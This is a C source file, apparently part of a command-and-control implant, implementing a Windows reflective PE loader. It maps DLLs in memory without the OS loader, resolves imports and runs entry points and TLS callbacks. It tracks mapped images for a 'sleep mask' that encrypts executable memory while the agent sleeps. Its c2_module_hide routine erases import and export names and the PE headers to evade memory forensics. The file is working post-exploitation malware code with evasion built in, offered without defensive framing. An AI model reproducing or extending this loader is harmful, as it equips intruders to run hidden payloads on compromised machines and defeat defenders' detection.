/*
 * image.c — Windows in-memory PE loader.
 *
 * This is the counterpart of the Linux elfload.c: it maps a DLL image without
 * the OS loader, applies base relocations, resolves imports through the PEB and
 * ntdll's LdrLoadDll, runs TLS callbacks, and exposes named exports. The COFFLoader DLL
 * and any other dependency image are mapped through this path and released
 * before the agent returns to its message loop.
 *
 * Every offset comes from an untrusted image and is validated against
 * SizeOfImage before it is read or written.
 */

#define WIN32_LEAN_AND_MEAN

#include "platform.h"

#include "ndll.h"

#include <windows.h>

#include "api.h"
#include "image.h"

#include <stdatomic.h>
#include <stdlib.h>

#ifdef C2_PE_TRACE
#include <stdio.h>
#define PE_TRACE(...)                                                          \
  do {                                                                         \
    fprintf(stderr, __VA_ARGS__);                                              \
    fflush(stderr);                                                            \
  } while (0)
#else
#define PE_TRACE(...)                                                          \
  do {                                                                         \
  } while (0)
#endif

struct c2_module {
  uint8_t *base;
  size_t size;
  void *entry;
  int initialized;
};

/* Live manually mapped PE images. The Windows sleep mask collects these in
 * addition to the agent image so every executable allocation loses RX and is
 * encrypted during sleep. */
#define C2_WIN_MAX_MODULES 8u

static uintptr_t g_module_bases[C2_WIN_MAX_MODULES];
static size_t g_module_count;
static atomic_flag g_module_lock = ATOMIC_FLAG_INIT;

static void module_lock(void) {
  while (
      atomic_flag_test_and_set_explicit(&g_module_lock, memory_order_acquire))
    ;
}

static void module_unlock(void) {
  atomic_flag_clear_explicit(&g_module_lock, memory_order_release);
}

static int module_track(uintptr_t base) {
  if (base == 0)
    return -1;
  module_lock();
  int rc = -1;
  if (g_module_count < C2_WIN_MAX_MODULES) {
    g_module_bases[g_module_count++] = base;
    rc = 0;
  }
  module_unlock();
  return rc;
}

static void module_untrack(uintptr_t base) {
  if (base == 0)
    return;
  module_lock();
  for (size_t i = 0; i < g_module_count; i++) {
    if (g_module_bases[i] != base)
      continue;
    g_module_bases[i] = g_module_bases[g_module_count - 1];
    g_module_count--;
    break;
  }
  module_unlock();
}

int c2_win_module_bases(uintptr_t *out, size_t cap, size_t *count) {
  if (out == NULL || count == NULL)
    return -1;
  module_lock();
  size_t n = g_module_count;
  int rc = n <= cap ? 0 : -1;
  if (rc == 0)
    for (size_t i = 0; i < n; i++)
      out[i] = g_module_bases[i];
  module_unlock();
  *count = n;
  return rc;
}

static int rva_ok(size_t image_size, DWORD rva, size_t len) {
  return (size_t)rva <= image_size && len <= image_size - (size_t)rva;
}

static int rva_array_ok(size_t image_size, DWORD rva, uint32_t count,
                        size_t element) {
  if ((size_t)rva > image_size)
    return 0;
  return count <= (image_size - (size_t)rva) / element;
}

static int machine_matches_host(WORD machine) {
#if defined(_M_ARM64)
  return machine == IMAGE_FILE_MACHINE_ARM64;
#elif defined(_M_X64) || defined(__x86_64__)
  return machine == IMAGE_FILE_MACHINE_AMD64;
#elif defined(_M_IX86) || defined(__i386__)
  return machine == IMAGE_FILE_MACHINE_I386;
#else
  (void)machine;
  return 0;
#endif
}

static IMAGE_NT_HEADERS *nt_headers(const uint8_t *image, size_t len) {
  if (image == NULL || len < sizeof(IMAGE_DOS_HEADER))
    return NULL;
  const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)image;
  if (dos->e_magic != IMAGE_DOS_SIGNATURE)
    return NULL;
  LONG lfanew = dos->e_lfanew;
  if (lfanew <= 0 || (size_t)lfanew > len - sizeof(IMAGE_NT_HEADERS))
    return NULL;
  IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(image + lfanew);
  if (nt->Signature != IMAGE_NT_SIGNATURE)
    return NULL;
  if (nt->FileHeader.SizeOfOptionalHeader < sizeof(IMAGE_OPTIONAL_HEADER))
    return NULL;
  size_t sec_off = (size_t)((const uint8_t *)IMAGE_FIRST_SECTION(nt) - image);
  size_t sec_size =
      (size_t)nt->FileHeader.NumberOfSections * sizeof(IMAGE_SECTION_HEADER);
  if (sec_off > len || sec_size > len - sec_off)
    return NULL;
  return nt;
}

static int copy_image(c2_module *m, const uint8_t *image, size_t len,
                      IMAGE_NT_HEADERS *nt) {
  DWORD size_of_image = nt->OptionalHeader.SizeOfImage;
  if (size_of_image == 0 || size_of_image > (64u << 20))
    return 0;
  if (nt->OptionalHeader.SizeOfHeaders > len ||
      nt->OptionalHeader.SizeOfHeaders > size_of_image)
    return 0;

  m->base =
      (uint8_t *)c2_win_alloc((void *)(uintptr_t)nt->OptionalHeader.ImageBase,
                              size_of_image, PAGE_READWRITE);
  if (m->base == NULL)
    m->base = (uint8_t *)c2_win_alloc(NULL, size_of_image, PAGE_READWRITE);
  if (m->base == NULL)
    return 0;
  PE_TRACE("pe: preferred=%p actual=%p\n",
           (void *)(uintptr_t)nt->OptionalHeader.ImageBase, (void *)m->base);
  m->size = size_of_image;
  memcpy(m->base, image, nt->OptionalHeader.SizeOfHeaders);

  IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
  for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
    DWORD va = sec[i].VirtualAddress;
    DWORD vsize = sec[i].Misc.VirtualSize;
    DWORD raw = sec[i].SizeOfRawData;
    DWORD ptr = sec[i].PointerToRawData;
    size_t span = vsize > raw ? vsize : raw;
    if (span == 0)
      continue;
    if (!rva_ok(size_of_image, va, span))
      return 0;
    if (raw != 0) {
      if ((size_t)ptr > len || raw > len - (size_t)ptr)
        return 0;
      memcpy(m->base + va, image + ptr, raw);
    }
  }
  return 1;
}

static int apply_relocations(c2_module *m, IMAGE_NT_HEADERS *nt) {
  uintptr_t preferred = (uintptr_t)nt->OptionalHeader.ImageBase;
  uintptr_t actual = (uintptr_t)m->base;
  intptr_t delta = (intptr_t)(actual - preferred);

  IMAGE_DATA_DIRECTORY dir =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
  /* Validate the table even when the image landed at its preferred base: a
   * directory outside the image is malformed regardless of whether it is
   * applied. */
  if (dir.Size == 0)
    return delta == 0;
  if (!rva_ok(m->size, dir.VirtualAddress, dir.Size))
    return 0;
  if (delta == 0)
    return 1;

  size_t off = 0;
  while (off < dir.Size) {
    if (off + sizeof(IMAGE_BASE_RELOCATION) > dir.Size)
      return 0;
    IMAGE_BASE_RELOCATION *blk =
        (IMAGE_BASE_RELOCATION *)(m->base + dir.VirtualAddress + off);
    if (blk->SizeOfBlock < sizeof(*blk) || blk->SizeOfBlock > dir.Size - off)
      return 0;
    size_t count = (blk->SizeOfBlock - sizeof(*blk)) / sizeof(WORD);
    WORD *entry = (WORD *)(blk + 1);
    for (size_t i = 0; i < count; i++) {
      unsigned type = entry[i] >> 12;
      unsigned ofs = entry[i] & 0x0fff;
      if (type == IMAGE_REL_BASED_ABSOLUTE)
        continue;
      if ((size_t)blk->VirtualAddress > m->size ||
          ofs > m->size - (size_t)blk->VirtualAddress)
        return 0;
      DWORD target = blk->VirtualAddress + ofs;
      size_t width = sizeof(uint64_t);
      if (type == IMAGE_REL_BASED_HIGH || type == IMAGE_REL_BASED_LOW)
        width = sizeof(uint16_t);
      else if (type == IMAGE_REL_BASED_HIGHLOW)
        width = sizeof(uint32_t);
      if (!rva_ok(m->size, target, width))
        return 0;
      void *p = m->base + target;
      switch (type) {
      case IMAGE_REL_BASED_HIGH:
        *(uint16_t *)p =
            (uint16_t)(*(uint16_t *)p + (uint16_t)((uintptr_t)delta >> 16));
        break;
      case IMAGE_REL_BASED_LOW:
        *(uint16_t *)p = (uint16_t)(*(uint16_t *)p + (uint16_t)delta);
        break;
      case IMAGE_REL_BASED_HIGHLOW:
        *(uint32_t *)p = (uint32_t)(*(uint32_t *)p + (uint32_t)delta);
        break;
#if defined(_WIN64)
      case IMAGE_REL_BASED_DIR64:
        *(uint64_t *)p = *(uint64_t *)p + (uint64_t)delta;
        break;
#endif
      default:
        return 0;
      }
    }
    off += blk->SizeOfBlock;
  }
  return 1;
}

static int resolve_imports(c2_module *m, IMAGE_NT_HEADERS *nt) {
  IMAGE_DATA_DIRECTORY dir =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
  if (dir.Size == 0)
    return 1;
  if (!rva_ok(m->size, dir.VirtualAddress, dir.Size))
    return 0;

  IMAGE_IMPORT_DESCRIPTOR *desc =
      (IMAGE_IMPORT_DESCRIPTOR *)(m->base + dir.VirtualAddress);
  size_t desc_count = dir.Size / sizeof(*desc);
  for (size_t i = 0; i < desc_count; i++) {
    if (desc[i].Name == 0)
      break;
    if (!rva_ok(m->size, desc[i].Name, 1))
      return 0;
    const char *dll = (const char *)(m->base + desc[i].Name);
    size_t dll_avail = m->size - desc[i].Name;
    if (memchr(dll, '\0', dll_avail) == NULL)
      return 0;
    void *lib = c2_win_module_load(dll);
    if (lib == NULL)
      return 0;

    DWORD lookup_rva = desc[i].OriginalFirstThunk != 0
                           ? desc[i].OriginalFirstThunk
                           : desc[i].FirstThunk;
    if (!rva_ok(m->size, lookup_rva, sizeof(IMAGE_THUNK_DATA)) ||
        !rva_ok(m->size, desc[i].FirstThunk, sizeof(IMAGE_THUNK_DATA)))
      return 0;
    IMAGE_THUNK_DATA *lookup = (IMAGE_THUNK_DATA *)(m->base + lookup_rva);
    IMAGE_THUNK_DATA *iat = (IMAGE_THUNK_DATA *)(m->base + desc[i].FirstThunk);

    for (size_t t = 0; t < m->size / sizeof(IMAGE_THUNK_DATA); t++) {
      if (!rva_ok(m->size, (DWORD)((uint8_t *)&lookup[t] - m->base),
                  sizeof(IMAGE_THUNK_DATA)) ||
          !rva_ok(m->size, (DWORD)((uint8_t *)&iat[t] - m->base),
                  sizeof(IMAGE_THUNK_DATA)))
        return 0;
      ULONG_PTR value = lookup[t].u1.AddressOfData;
      if (value == 0)
        break;

      FARPROC fn = NULL;
      const char *import_name = NULL;
      if ((value & IMAGE_ORDINAL_FLAG) != 0) {
        fn = (FARPROC)c2_win_module_symbol(lib, NULL,
                                           (unsigned)(value & 0xffff));
      } else {
        DWORD name_rva = (DWORD)value;
        if (!rva_ok(m->size, name_rva, sizeof(WORD)))
          return 0;
        IMAGE_IMPORT_BY_NAME *name =
            (IMAGE_IMPORT_BY_NAME *)(m->base + name_rva);
        size_t avail = m->size - name_rva - sizeof(WORD);
        if (memchr(name->Name, 0, avail) == NULL)
          return 0;
        import_name = name->Name;
        fn = (FARPROC)c2_win_module_symbol(lib, name->Name, 0);
      }
      (void)import_name;
      if (fn == NULL) {
        PE_TRACE("pe: unresolved %s!%s\n", dll,
                 import_name != NULL ? import_name : "#ordinal");
        return 0;
      }
      iat[t].u1.Function = (ULONG_PTR)fn;
    }
  }
  return 1;
}

static int run_tls_callbacks(c2_module *m, IMAGE_NT_HEADERS *nt) {
  IMAGE_DATA_DIRECTORY dir =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
  if (dir.Size == 0)
    return 1;
  if (!rva_ok(m->size, dir.VirtualAddress, sizeof(IMAGE_TLS_DIRECTORY)))
    return 0;
  IMAGE_TLS_DIRECTORY *tls =
      (IMAGE_TLS_DIRECTORY *)(m->base + dir.VirtualAddress);
  uintptr_t cb = (uintptr_t)tls->AddressOfCallBacks;
  if (cb == 0)
    return 1;
  uintptr_t lo = (uintptr_t)m->base;
  uintptr_t hi = lo + m->size;
  if (cb < lo || cb >= hi || (cb & (sizeof(void *) - 1)) != 0)
    return 0;
  PIMAGE_TLS_CALLBACK *callbacks = (PIMAGE_TLS_CALLBACK *)cb;
  for (size_t i = 0; i < 64; i++) {
    if (cb > hi - sizeof(void *) ||
        (uintptr_t)cb + (i + 1) * sizeof(void *) > hi)
      return 0;
    uintptr_t fn = (uintptr_t)callbacks[i];
    if (fn == 0)
      break;
    if (fn < lo || fn >= hi)
      return 0;
    callbacks[i]((PVOID)m->base, DLL_PROCESS_ATTACH, NULL);
  }
  return 1;
}

static void protect_sections(c2_module *m, IMAGE_NT_HEADERS *nt) {
  IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
  for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
    DWORD va = sec[i].VirtualAddress;
    DWORD vsize = sec[i].Misc.VirtualSize;
    DWORD raw = sec[i].SizeOfRawData;
    size_t span = vsize > raw ? vsize : raw;
    if (span == 0 || !rva_ok(m->size, va, span))
      continue;
    DWORD prot = PAGE_READONLY;
    if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)
      prot = (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
                 ? PAGE_EXECUTE_READWRITE
                 : PAGE_EXECUTE_READ;
    else if (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
      prot = PAGE_READWRITE;
    DWORD old = 0;
    c2_win_protect(m->base + va, span, prot, &old);
  }
  if (nt->OptionalHeader.SizeOfHeaders != 0) {
    DWORD old = 0;
    c2_win_protect(m->base, nt->OptionalHeader.SizeOfHeaders, PAGE_READONLY,
                   &old);
  }
}

/* Protection protect_sections gave the section containing `rva`. The image is
 * no longer writable there, so a zeroing pass temporarily restores it. */
static DWORD section_protection(const c2_module *m, DWORD rva) {
  IMAGE_NT_HEADERS *nt = nt_headers(m->base, m->size);
  if (nt == NULL)
    return PAGE_READONLY;
  IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
  for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
    DWORD va = sec[i].VirtualAddress;
    DWORD span = sec[i].Misc.VirtualSize > sec[i].SizeOfRawData
                     ? sec[i].Misc.VirtualSize
                     : sec[i].SizeOfRawData;
    if (rva < va || rva - va >= span)
      continue;
    if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)
      return (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
                 ? PAGE_EXECUTE_READWRITE
                 : PAGE_EXECUTE_READ;
    if (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)
      return PAGE_READWRITE;
    return PAGE_READONLY;
  }
  return PAGE_READONLY;
}

static void zero_region(void *addr, size_t len, DWORD prot) {
  DWORD old = 0;
  if (!c2_win_protect(addr, len, PAGE_READWRITE, &old))
    return;
  memset(addr, 0, len);
  DWORD restore = 0;
  (void)c2_win_protect(addr, len, prot, &restore);
}

static void zero_rva_string(c2_module *m, DWORD rva) {
  if (m == NULL || rva == 0 || !rva_ok(m->size, rva, 1))
    return;
  const char *s = (const char *)(m->base + rva);
  const char *nul = (const char *)memchr(s, '\0', m->size - rva);
  if (nul != NULL)
    zero_region((void *)s, (size_t)(nul - s) + 1, section_protection(m, rva));
}

void c2_module_hide(c2_module *m) {
  if (m == NULL || m->base == NULL || m->size == 0)
    return;
  IMAGE_NT_HEADERS *nt = nt_headers(m->base, m->size);
  if (nt == NULL)
    return;

  /* Import names, then the descriptor table itself. OriginalFirstThunk is
   * read-only after load; the bound IAT holds addresses, not names. A mingw
   * import directory size spans the whole .idata, including the IAT, so zero
   * only the descriptors that were walked plus their terminator. */
  IMAGE_DATA_DIRECTORY imp =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
  if (imp.Size != 0 && rva_ok(m->size, imp.VirtualAddress, imp.Size)) {
    IMAGE_IMPORT_DESCRIPTOR *desc =
        (IMAGE_IMPORT_DESCRIPTOR *)(m->base + imp.VirtualAddress);
    size_t count = imp.Size / sizeof(*desc);
    size_t used = 0;
    for (size_t i = 0; i < count; i++) {
      used = i + 1;
      if (desc[i].Name == 0)
        break;
      zero_rva_string(m, desc[i].Name);
      if (desc[i].OriginalFirstThunk == 0 ||
          !rva_ok(m->size, desc[i].OriginalFirstThunk,
                  sizeof(IMAGE_THUNK_DATA)))
        continue;
      IMAGE_THUNK_DATA *lookup =
          (IMAGE_THUNK_DATA *)(m->base + desc[i].OriginalFirstThunk);
      size_t max =
          (m->size - desc[i].OriginalFirstThunk) / sizeof(IMAGE_THUNK_DATA);
      for (size_t t = 0; t < max; t++) {
        ULONG_PTR value = lookup[t].u1.AddressOfData;
        if (value == 0)
          break;
        if ((value & IMAGE_ORDINAL_FLAG) != 0)
          continue;
        DWORD name_rva = (DWORD)value;
        if (rva_ok(m->size, name_rva, sizeof(WORD)))
          zero_rva_string(m, name_rva + (DWORD)sizeof(WORD));
      }
    }
    zero_region(m->base + imp.VirtualAddress, used * sizeof(*desc),
                section_protection(m, imp.VirtualAddress));
  }

  /* Export module and symbol names. The tables stay; every lookup after this
   * call fails because the names are gone. */
  IMAGE_DATA_DIRECTORY exp =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
  if (exp.Size != 0 &&
      rva_ok(m->size, exp.VirtualAddress, sizeof(IMAGE_EXPORT_DIRECTORY))) {
    IMAGE_EXPORT_DIRECTORY *ed =
        (IMAGE_EXPORT_DIRECTORY *)(m->base + exp.VirtualAddress);
    zero_rva_string(m, ed->Name);
    if (ed->NumberOfNames != 0 &&
        rva_array_ok(m->size, ed->AddressOfNames, ed->NumberOfNames,
                     sizeof(DWORD))) {
      DWORD *names = (DWORD *)(m->base + ed->AddressOfNames);
      for (DWORD i = 0; i < ed->NumberOfNames; i++)
        zero_rva_string(m, names[i]);
    }
  }

  /* The MZ/PE headers and section names go last; nt_headers stops working. */
  DWORD hdr = nt->OptionalHeader.SizeOfHeaders;
  if (hdr != 0 && hdr <= m->size)
    zero_region(m->base, hdr, PAGE_READONLY);
}

c2_module *c2_module_map(const uint8_t *image, size_t len, char *err,
                         size_t err_cap) {
  if (image == NULL || len == 0)
    return NULL;
  IMAGE_NT_HEADERS *nt = nt_headers(image, len);
  if (nt == NULL) {
    c2_err_set(err, (int)err_cap, "not a PE image");
    return NULL;
  }
  if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR_MAGIC) {
    c2_err_set(err, (int)err_cap, "wrong PE architecture");
    return NULL;
  }
  if (!machine_matches_host(nt->FileHeader.Machine)) {
    c2_err_set(err, (int)err_cap, "PE image is for a different machine");
    return NULL;
  }

  PE_TRACE("pe: headers ok\n");
  c2_module *m = (c2_module *)calloc(1, sizeof(*m));
  if (m == NULL) {
    c2_err_set(err, (int)err_cap, "out of memory");
    return NULL;
  }
  PE_TRACE("pe: mapping size=%lu\n",
           (unsigned long)nt->OptionalHeader.SizeOfImage);
  if (!copy_image(m, image, len, nt)) {
    c2_module_free(m);
    c2_err_set(err, (int)err_cap, "cannot map image");
    return NULL;
  }
  if (module_track((uintptr_t)m->base) != 0) {
    c2_module_free(m);
    c2_err_set(err, (int)err_cap, "too many mapped images");
    return NULL;
  }
  PE_TRACE("pe: mapped base=%p\n", (void *)m->base);
  if (!apply_relocations(m, nt)) {
    c2_module_free(m);
    c2_err_set(err, (int)err_cap, "invalid relocations");
    return NULL;
  }
  PE_TRACE("pe: relocated\n");
  if (!resolve_imports(m, nt)) {
    c2_module_free(m);
    c2_err_set(err, (int)err_cap, "unresolved import");
    return NULL;
  }
  PE_TRACE("pe: imports ok\n");
  protect_sections(m, nt);
  FlushInstructionCache(GetCurrentProcess(), m->base, m->size);

  /* A manually mapped image starts with an uninitialized CRT. Its entry point
   * is DllMainCRTStartup for mingw/MSVC images and must run first: it
   * initializes malloc, the onexit table and C/C++ constructors. The TLS
   * callback list of a mingw image contains the frame/constructor registrars,
   * which assume that CRT state exists, so they run after the entry point.
   * The OS loader orders callbacks first only because it has already mapped an
   * initialized CRT image. */
  DWORD entry_rva = nt->OptionalHeader.AddressOfEntryPoint;
  if (entry_rva != 0) {
    if (!rva_ok(m->size, entry_rva, 1)) {
      c2_module_free(m);
      c2_err_set(err, (int)err_cap, "invalid entry point");
      return NULL;
    }
    typedef BOOL(WINAPI * dll_main_fn)(HINSTANCE, DWORD, LPVOID);
    dll_main_fn dll_main = (dll_main_fn)(m->base + entry_rva);
    m->entry = (void *)dll_main;
    PE_TRACE("pe: calling DllMain %p\n", (void *)dll_main);
    if (!dll_main((HINSTANCE)m->base, DLL_PROCESS_ATTACH, NULL)) {
      c2_module_free(m);
      c2_err_set(err, (int)err_cap, "DLL initialization failed");
      return NULL;
    }
    m->initialized = 1;
  }
  if (!run_tls_callbacks(m, nt)) {
    c2_module_free(m);
    c2_err_set(err, (int)err_cap, "invalid TLS callbacks");
    return NULL;
  }
  PE_TRACE("pe: ready\n");
  return m;
}

static int name_equals(const c2_module *m, DWORD rva, const char *name) {
  if (!rva_ok(m->size, rva, 1))
    return 0;
  const char *s = (const char *)(m->base + rva);
  size_t avail = m->size - rva;
  size_t n = 0;
  while (n < avail && s[n] != '\0')
    n++;
  if (n == avail)
    return 0;
  return strcmp(s, name) == 0;
}

void *c2_module_sym(const c2_module *m, const char *name) {
  if (m == NULL || name == NULL)
    return NULL;
  IMAGE_NT_HEADERS *nt = nt_headers(m->base, m->size);
  if (nt == NULL)
    return NULL;
  IMAGE_DATA_DIRECTORY dir =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
  if (dir.Size == 0 ||
      !rva_ok(m->size, dir.VirtualAddress, sizeof(IMAGE_EXPORT_DIRECTORY)))
    return NULL;
  IMAGE_EXPORT_DIRECTORY *exp =
      (IMAGE_EXPORT_DIRECTORY *)(m->base + dir.VirtualAddress);
  if (exp->NumberOfNames == 0 || exp->AddressOfNames == 0 ||
      exp->AddressOfNameOrdinals == 0 || exp->AddressOfFunctions == 0)
    return NULL;
  if (exp->NumberOfFunctions == 0 ||
      !rva_array_ok(m->size, exp->AddressOfNames, exp->NumberOfNames,
                    sizeof(DWORD)) ||
      !rva_array_ok(m->size, exp->AddressOfNameOrdinals, exp->NumberOfNames,
                    sizeof(WORD)) ||
      !rva_array_ok(m->size, exp->AddressOfFunctions, exp->NumberOfFunctions,
                    sizeof(DWORD)))
    return NULL;

  DWORD *names = (DWORD *)(m->base + exp->AddressOfNames);
  WORD *ordinals = (WORD *)(m->base + exp->AddressOfNameOrdinals);
  DWORD *functions = (DWORD *)(m->base + exp->AddressOfFunctions);

  for (DWORD i = 0; i < exp->NumberOfNames; i++) {
    if (!name_equals(m, names[i], name))
      continue;
    WORD ord = ordinals[i];
    if (ord >= exp->NumberOfFunctions)
      return NULL;
    DWORD fn = functions[ord];
    /* A forwarder points inside the export directory. */
    if (fn >= dir.VirtualAddress && fn < dir.VirtualAddress + dir.Size) {
      if (!rva_ok(m->size, fn, 1))
        return NULL;
      char fwd[256];
      const char *s = (const char *)(m->base + fn);
      size_t avail = m->size - fn;
      size_t n = 0;
      while (n < avail && s[n] != '\0' && n < sizeof(fwd) - 1) {
        fwd[n] = s[n];
        n++;
      }
      if (n == avail)
        return NULL;
      fwd[n] = '\0';
      char *dot = strrchr(fwd, '.');
      if (dot == NULL)
        return NULL;
      *dot = '\0';
      void *lib = c2_win_module_load(fwd);
      if (lib == NULL)
        return NULL;
      if (dot[1] == '#')
        return c2_win_module_symbol(lib, NULL,
                                    (unsigned)strtoul(dot + 2, NULL, 10));
      return c2_win_module_symbol(lib, dot + 1, 0);
    }
    if (!rva_ok(m->size, fn, 1))
      return NULL;
    return m->base + fn;
  }
  return NULL;
}

void c2_module_free(c2_module *m) {
  if (m == NULL)
    return;
  module_untrack((uintptr_t)m->base);
  if (m->initialized && m->entry != NULL) {
    typedef BOOL(WINAPI * dll_main_fn)(HINSTANCE, DWORD, LPVOID);
    ((dll_main_fn)m->entry)((HINSTANCE)m->base, DLL_PROCESS_DETACH, NULL);
    m->initialized = 0;
  }
  if (m->base != NULL) {
    DWORD old = 0;
    if (c2_win_protect(m->base, m->size, PAGE_READWRITE, &old))
      memset(m->base, 0, m->size);
    c2_win_free(m->base);
  }
  free(m);
}
